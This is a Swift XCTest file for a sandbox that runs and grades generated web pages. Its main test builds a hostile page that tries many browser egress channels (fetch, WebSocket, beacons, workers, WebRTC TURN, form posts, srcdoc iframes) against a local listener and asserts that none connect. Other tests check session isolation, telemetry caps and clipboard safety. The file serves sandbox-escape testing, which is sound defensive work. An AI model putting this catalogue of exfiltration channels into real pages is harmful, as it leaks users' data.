import WebKit
import XCTest
@testable import VincennesKit

@MainActor
final class LabTests: XCTestCase {
    private func open(_ html: String, on bridge: CoreBridge, network: String = "none") async throws -> LabOpening {
        let made: Artifact = try await bridge.call("artifact.create", ["files": ["index.html": .string(html)], "source": ["type": "manual"]])
        return try await bridge.call("lab.open", ["artifact": .string(made.id), "network": .string(network)])
    }

    private func verdict(_ html: String) async throws -> Verdict {
        let bridge = try practiceBridge()
        let opening = try await open(html, on: bridge)
        let raw = await LabTester.run(opening: opening, scripts: try await bridge.call("lab.scripts"), bridge: bridge)
        return try await bridge.call("lab.report", ["session": .string(opening.session), "raw": raw])
    }

    private func page(_ body: String, head: String = "") -> String {
        "<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\"><title>T</title>\(head)</head><body>\(body)</body></html>"
    }

    private func status(_ verdict: Verdict, _ id: String) -> String? { verdict.checks.first { $0.id == id }?.status }

    /// S3. The page tries every way out it knows. The listener must not see one connection.
    func testHostileArtifactReachesNothing() async throws {
        let bridge = try practiceBridge()
        let listener = try await Listener()
        let target = "127.0.0.1:\(listener.port)"
        let attack = """
        <link rel="preconnect" href="http://\(target)"><link rel="dns-prefetch" href="//\(target)"><link rel="stylesheet" href="http://\(target)/a.css">
        <link rel="prefetch" href="http://\(target)/p"><link rel="preload" as="image" href="http://\(target)/l">
        <img src="http://\(target)/i.png"><iframe src="http://\(target)/f"></iframe><video src="http://\(target)/v"></video>
        <object data="http://\(target)/o"></object><style>body{background:url(http://\(target)/bg)}</style>
        <form id="form" action="http://\(target)/form" method="post"><input name="a" value="b"></form>
        <a id="ping" href="#x" ping="http://\(target)/ping">x</a><iframe id="blank"></iframe><p>Visible text</p>
        <script>
        const go = f => { try { const r = f(); if (r && r.catch) r.catch(() => {}); } catch (e) {} };
        const at = "http://\(target)/";
        function all() {
          go(() => fetch(at + "fetch", { mode: "no-cors", method: "POST", body: "x" }));
          go(() => { const x = new XMLHttpRequest(); x.open("GET", at + "xhr"); x.send(); });
          go(() => new WebSocket("ws://\(target)/ws"));
          go(() => new EventSource(at + "es"));
          go(() => navigator.sendBeacon(at + "beacon", "x"));
          go(() => { new Image().src = at + "img"; });
          go(() => import(at + "m.js"));
          go(() => new Worker(at + "w.js"));
          go(() => new Worker(URL.createObjectURL(new Blob([`fetch("${at}worker").catch(()=>{}); try { importScripts("${at}is.js") } catch (e) {}`]))));
          go(() => window.open(at + "open"));
          go(() => document.getElementById("form").submit());
          go(() => document.getElementById("ping").click());
          go(() => { const s = document.createElement("script"); s.src = at + "s.js"; document.body.append(s); });
          go(() => document.getElementById("blank").contentWindow.fetch(at + "inner", { mode: "no-cors" }));
          go(() => { const f = document.createElement("iframe"); f.srcdoc = `<img src="${at}srcdoc"><script>fetch("${at}srcdocfetch")<\\/script>`; document.body.append(f); });
          for (const w of [window, document.getElementById("blank").contentWindow]) go(() => {
            const P = w.RTCPeerConnection || w.webkitRTCPeerConnection; if (!P) return;
            window.rtc = true;
            const p = new P({ iceServers: [{ urls: "turn:\(target)?transport=tcp", username: "u", credential: "c" }] });
            p.createDataChannel("x"); p.createOffer().then(o => p.setLocalDescription(o));
          });
          go(() => { const f = document.createElement("iframe"); document.body.append(f); if (f.contentWindow.RTCPeerConnection) window.rtc = true; });
          go(() => { location.href = at + "nav"; });
        }
        all(); addEventListener("load", () => { all(); setTimeout(all, 300); });
        </script>
        """
        let opening = try await open(attack, on: bridge)
        let stage = try await LabStage.make(opening: opening, scripts: try await bridge.call("lab.scripts"), bridge: bridge)
        let window = hostInWindow(stage.webView)
        defer { window.close() }
        stage.load()
        _ = await stage.loaded(within: 8)
        try await Task.sleep(nanoseconds: 3_000_000_000)
        let text = try await stage.webView.callAsyncJavaScript("return document.body.innerText + (window.rtc ? ' RTC' : '')", arguments: [:], in: nil, contentWorld: .page) as? String
        XCTAssertEqual(text?.contains("Visible text"), true, "The page must have run for this test to mean anything")
        XCTAssertEqual(text?.contains("RTC"), false, "WebRTC must be gone from the page and from blank frames")
        XCTAssertFalse(stage.refused.isEmpty, "The page tried to leave")
        XCTAssertEqual(listener.count, 0, "Something got out")

        // Control: the listener does count a page without the Lab around it.
        let open = WKWebView(frame: NSRect(x: 0, y: 0, width: 300, height: 300))
        let other = hostInWindow(open)
        defer { other.close() }
        open.loadHTMLString("<img src=\"http://\(target)/i.png\">", baseURL: URL(string: "http://\(target)/"))
        await eventually(10, "control connection") { listener.count > 0 }
        stage.close()
    }

    /// S2. Whatever a page posts, only capped text comes through.
    func testTelemetryIsCapped() async throws {
        let bridge = try practiceBridge()
        let opening = try await open(page("""
        <p>x</p><script>
        const h = window.webkit.messageHandlers.lab;
        for (const m of [1, null, "text", [], { t: "run", cmd: "key.clear" }, { t: "log", level: {}, text: 5 }]) h.postMessage(m);
        for (let i = 0; i < 5000; i++) h.postMessage({ t: "log", level: "error", text: "A".repeat(9000) });
        </script>
        """), on: bridge)
        let stage = try await LabStage.make(opening: opening, scripts: try await bridge.call("lab.scripts"), bridge: bridge)
        let window = hostInWindow(stage.webView)
        defer { window.close(); stage.close() }
        stage.load()
        await eventually(20, "logs arrive") { stage.logs.count == 1000 }
        XCTAssertTrue(stage.logs.allSatisfy { $0.text.count <= 2000 })
    }

    func testAnotherSessionIsOutOfReach() async throws {
        let bridge = try practiceBridge()
        let secret = try await open(page("<p>SECRET</p>"), on: bridge)
        let opening = try await open(page("""
        <p id="out">waiting</p><script>
        fetch("vincennes-lab://\(secret.session)/").then(r => r.text()).then(t => out.textContent = t).catch(() => out.textContent = "refused");
        </script>
        """), on: bridge)
        let stage = try await LabStage.make(opening: opening, scripts: try await bridge.call("lab.scripts"), bridge: bridge)
        let window = hostInWindow(stage.webView)
        defer { window.close(); stage.close() }
        stage.load()
        await eventually(10, "fetch settles") {
            let text = try? await stage.webView.callAsyncJavaScript("return document.getElementById('out').textContent", arguments: [:], in: nil, contentWorld: .page) as? String
            return text == "refused"
        }
    }

    /// Testing presses a page's Copy buttons, which must not touch the person's clipboard.
    func testClipboardSurvivesATest() async throws {
        NSPasteboard.general.clearContents()
        NSPasteboard.general.setString("MINE", forType: .string)
        let result = try await verdict(page("""
        <h1>Copy</h1><p id="p">THEIRS</p>
        <button id="a">Copy the old way</button><button id="b">Copy the new way</button>
        <script>
        a.onclick = () => { const r = document.createRange(); r.selectNodeContents(p); getSelection().removeAllRanges(); getSelection().addRange(r); document.execCommand("copy"); };
        b.onclick = () => navigator.clipboard && navigator.clipboard.writeText("THEIRS");
        </script>
        """))
        XCTAssertEqual(status(result, "controls"), "pass", "\(result.checks)")
        XCTAssertEqual(NSPasteboard.general.string(forType: .string), "MINE")
    }

    func testGoodPagePasses() async throws {
        let result = try await verdict(page("<main><h1>Counter</h1><output id=\"o\">0</output><button onclick=\"o.textContent=+o.textContent+1\">Add one</button></main>"))
        XCTAssertTrue(result.passed, "\(result.checks.filter { $0.status == "fail" })")
        XCTAssertEqual(result.score, 100)
    }

    func testBrokenButtonFails() async throws {
        let result = try await verdict(page("<h1>T</h1><button onclick=\"missing.textContent=1\">Go</button>"))
        XCTAssertFalse(result.passed)
        XCTAssertEqual(status(result, "controls"), "fail", "\(result.checks)")
    }

    func testOverflowAndLabels() async throws {
        let result = try await verdict(page("<h1>T</h1><div style=\"width:900px;height:20px;background:#ccc\">wide</div><input>"))
        XCTAssertEqual(status(result, "fits"), "fail", "\(result.checks)")
        XCTAssertEqual(status(result, "a11y"), "fail", "\(result.checks)")
    }

    func testStuckPageIsReportedNotAwaited() async throws {
        let start = Date()
        let result = try await verdict(page("<h1>T</h1><button onclick=\"for(;;){}\">Freeze</button>"))
        XCTAssertFalse(result.passed)
        XCTAssertLessThan(Date().timeIntervalSince(start), LabTester.timeLimit + 10)
    }

    func testReactComponentRunsOffline() async throws {
        let bridge = try practiceBridge()
        let source = """
        import React, { useState } from "react";
        import { Sun } from "lucide-react";
        export default function App() { const [n, set] = useState<number>(0);
          return <main className="p-4"><h1><Sun aria-hidden="true" /> Lamps</h1><button className="rounded bg-black text-white p-2" onClick={() => set(n + 1)}>Lit {n}</button></main>; }
        """
        let made: Artifact = try await bridge.call("artifact.create", ["kind": "react", "files": ["App.tsx": .string(source)], "entry": "App.tsx", "source": ["type": "manual"]])
        let opening: LabOpening = try await bridge.call("lab.open", ["artifact": .string(made.id)])
        let raw = await LabTester.run(opening: opening, scripts: try await bridge.call("lab.scripts"), bridge: bridge)
        let result: Verdict = try await bridge.call("lab.report", ["session": .string(opening.session), "raw": raw])
        XCTAssertTrue(result.passed, "\(result.checks.filter { $0.status == "fail" })")
    }
}
